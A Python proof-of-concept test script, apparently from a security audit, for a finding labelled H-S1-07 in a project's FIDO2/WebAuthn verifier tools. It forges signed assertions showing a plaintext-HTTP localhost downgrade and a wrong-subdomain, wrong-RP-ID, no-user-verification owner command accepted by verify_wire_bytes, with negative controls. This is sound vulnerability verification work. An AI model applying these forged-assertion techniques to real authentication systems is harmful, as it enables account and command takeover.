#!/usr/bin/env python3
"""
PoC for H-S1-07 (Class I — Confirmed Spec + Implementation Exploit, HIGH):
webauthn-fido2 Cross-Scheme HTTP Downgrade on Bare expected_hosts (`localhost:8443` /
`localhost`) Under allow_localhost_fido2, Plus Step 9b.4 Wire-vs-Domain Origin/RP/UV Trap.

Demonstrates against unmodified tools/seallink_ref.py and tools/seallink_verifier.py
with strict Draft 2020-12 JSON Schema validation ENABLED:
  1. Cross-scheme plaintext HTTP downgrade under allow_http_localhost=True:
     - When service_id="localhost:8443" (bare host:port, e.g., local TLS dev port),
       verify_auth_challenge() derives bare expected_hosts={"localhost:8443"}, and
       _expected_host_matches_origin() (seallink_ref.py:1532-1545) ADMITS a plaintext
       `http://localhost:8443` WebAuthn assertion (never enforcing scheme == "https")!
     - Likewise, when service_id="id/my-svc" with expected_rp_id="localhost" (deriving
       bare expected_hosts={"localhost"}), verify_auth_challenge() ADMITS `http://localhost`!
     - Explicit `expected_origin_hosts={"localhost:8443"}` ALSO admits `http://localhost:8443`!
  2. Step 9b.4 wire-vs-domain trap: Tier1Verifier.verify_wire_bytes() verifies FIDO2
     envelopes with expected_hosts=None, expected_rp_id unchecked, and required_presence=None
     (seallink_verifier.py:2388), ACCEPTING a FIDO2 `seallink-owner-command/1` from a
     wrong subdomain `https://evil.example.com` with `UV=0` (flags=0x01) even when the
     verifier has `expected_rp_id="app.example.com"` configured!
  3. Negative controls:
     - Explicit `service_id="https://localhost:8443"` rejects `http://localhost:8443` (WIRE_SIGNATURE);
     - `allow_http_localhost=False` (production default) rejects `http://localhost:8443` (WIRE_SIGNATURE);
     - Domain `sl.verify_signature_set` with `expected_hosts={"app.example.com"}` and
       `required_presence="uv"` rejects the wrong-subdomain / UV=0 assertion (WIRE_SIGNATURE).
"""

from __future__ import annotations

import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv


def main() -> None:
    assert sv.jsonschema_available(), "strict Draft 2020-12 jsonschema must be available"

    v_loc = sv.Tier1Verifier(
        enforce_schemas=True,
        require_jsonschema=True,
        enabled_modules=sv.ALL_OPTIONAL_MODULES,
        allow_http_localhost=True,
        expected_rp_id="localhost",
    )
    v_prod = sv.Tier1Verifier(
        enforce_schemas=True,
        require_jsonschema=True,
        enabled_modules=sv.ALL_OPTIONAL_MODULES,
        allow_http_localhost=False,
        expected_rp_id="localhost",
    )

    fido_sk = sl.deterministic_p256_privkey("h-s1-07-fido-key")
    fido_pk = sl.p256_compressed_pubkey(fido_sk)
    j_scope = ("main", v_loc.pinned_genesis)
    ch = sv.ChainView({
        "clock_watermark": 1770000000,
        "genesis": v_loc.pinned_genesis,
        "network": "main",
        "now": 1770000010,
        "tip_hash": "22" * 32,
        "tip_height": 750000,
    })

    # 1a. Bare host:port service_id="localhost:8443" ADMITS plaintext http://localhost:8443!
    nonce1 = "b1" * 32
    j1 = sv.FencedJournal("a1" * 32, chain_scope=j_scope)
    j1.auth_nonces[nonce1] = {
        "expires_at": 1770000100,
        "issued_at": 1770000000,
        "purpose": "auth-challenge",
        "service_id": "localhost:8443",
        "used": False,
    }
    ac_p1 = {
        "auth_alg": "fido2-es256",
        "auth_pubkey": fido_pk,
        "expires_at": 1770000100,
        "genesis": v_loc.pinned_genesis,
        "issued_at": 1770000000,
        "network": "main",
        "nonce": nonce1,
        "rp_id": "localhost",
        "service_id": "localhost:8443",
        "type": "seallink-auth-challenge/1",
    }
    env_http_8443 = sl.sign_envelope(
        ac_p1, [fido_sk], alg="fido2-es256", rp_id="localhost", origin="http://localhost:8443", fido2_flags=0x05
    )
    res1 = v_loc.verify_auth_challenge(env_http_8443, ch, j1, "localhost:8443")
    assert res1.verdict == "ADMIT", f"expected plaintext http://localhost:8443 downgrade ADMIT, got {res1}"

    # 1b. Namecoin service_id="id/my-svc" with expected_rp_id="localhost" derives bare {"localhost"} and ADMITS http://localhost!
    nonce2 = "b2" * 32
    j2 = sv.FencedJournal("a2" * 32, chain_scope=j_scope)
    j2.auth_nonces[nonce2] = {
        "expires_at": 1770000100,
        "issued_at": 1770000000,
        "purpose": "auth-challenge",
        "service_id": "id/my-svc",
        "used": False,
    }
    ac_p2 = dict(ac_p1, nonce=nonce2, service_id="id/my-svc")
    env_http_80 = sl.sign_envelope(
        ac_p2, [fido_sk], alg="fido2-es256", rp_id="localhost", origin="http://localhost", fido2_flags=0x05
    )
    res2 = v_loc.verify_auth_challenge(env_http_80, ch, j2, "id/my-svc")
    assert res2.verdict == "ADMIT", f"expected plaintext http://localhost ADMIT on id/my-svc, got {res2}"

    # 2. Step 9b.4 wire-vs-domain trap: verify_wire_bytes() ACCEPTS wrong-subdomain + wrong-rp_id + UV=0 FIDO2 owner-command!
    v_app = sv.Tier1Verifier(
        enforce_schemas=True,
        require_jsonschema=True,
        enabled_modules=sv.ALL_OPTIONAL_MODULES,
        expected_rp_id="app.example.com",
    )
    oc_payload = {
        "arguments": {"scope": "all"},
        "command": "keyholder-halt",
        "exp": 1770000300,
        "genesis": v_app.pinned_genesis,
        "iat": 1770000000,
        "level": 2,
        "network": "main",
        "nonce": "c1" * 32,
        "owner": "id/alice",
        "target_executor": "id/host-a",
        "type": "seallink-owner-command/1",
    }
    # Signed under parent rp_id="example.com", evil subdomain origin, and UV=0 (flags=0x01, UP only)!
    oc_env_evil = sl.sign_envelope(
        oc_payload, [fido_sk], alg="fido2-es256", rp_id="example.com", origin="https://evil.example.com", fido2_flags=0x01
    )
    ok_wire, _ = v_app.verify_wire_bytes(sl.jcs_encode(oc_env_evil))
    assert ok_wire, "expected verify_wire_bytes to accept wrong-rp_id / wrong-subdomain / UV=0 FIDO2 owner-command"

    # === NEGATIVE CONTROLS ===
    # NC1: Explicit scheme in service_id="https://localhost:8443" blocks http://localhost:8443
    nonce3 = "b3" * 32
    j3 = sv.FencedJournal("a3" * 32, chain_scope=j_scope)
    j3.auth_nonces[nonce3] = {
        "expires_at": 1770000100,
        "issued_at": 1770000000,
        "purpose": "auth-challenge",
        "service_id": "https://localhost:8443",
        "used": False,
    }
    ac_p3 = dict(ac_p1, nonce=nonce3, service_id="https://localhost:8443")
    env_http_nc = sl.sign_envelope(
        ac_p3, [fido_sk], alg="fido2-es256", rp_id="localhost", origin="http://localhost:8443", fido2_flags=0x05
    )
    res_nc1 = v_loc.verify_auth_challenge(env_http_nc, ch, j3, "https://localhost:8443")
    assert res_nc1.verdict == "REFUSE" and res_nc1.refusal_code == "WIRE_SIGNATURE"

    # NC2: Production default allow_http_localhost=False blocks http://localhost:8443 even on bare service_id
    j4 = sv.FencedJournal("a4" * 32, chain_scope=j_scope)
    j4.auth_nonces[nonce1] = dict(j1.auth_nonces[nonce1], used=False)
    res_nc2 = v_prod.verify_auth_challenge(env_http_8443, ch, j4, "localhost:8443")
    assert res_nc2.verdict == "REFUSE" and res_nc2.refusal_code == "WIRE_SIGNATURE"

    # NC3: Domain verify_signature_set with expected_hosts + required_presence="uv" blocks oc_env_evil
    ok_dom, code_dom = sl.verify_signature_set(
        sl.signing_digest(oc_payload),
        oc_env_evil["signatures"],
        expected_policy={"alg": "fido2-es256", "m": 1, "pks": [fido_pk], "rp_id": "example.com"},
        obj_type="seallink-owner-command/1",
        required_presence="uv",
        expected_hosts={"console.example.com"},
    )
    assert not ok_dom and code_dom == "WIRE_SIGNATURE"

    print("PASS H-S1-07: bare expected_hosts plaintext HTTP downgrade, Step 9b.4 wire-vs-domain RP/origin/UV trap, and negative controls verified.")


if __name__ == "__main__":
    main()
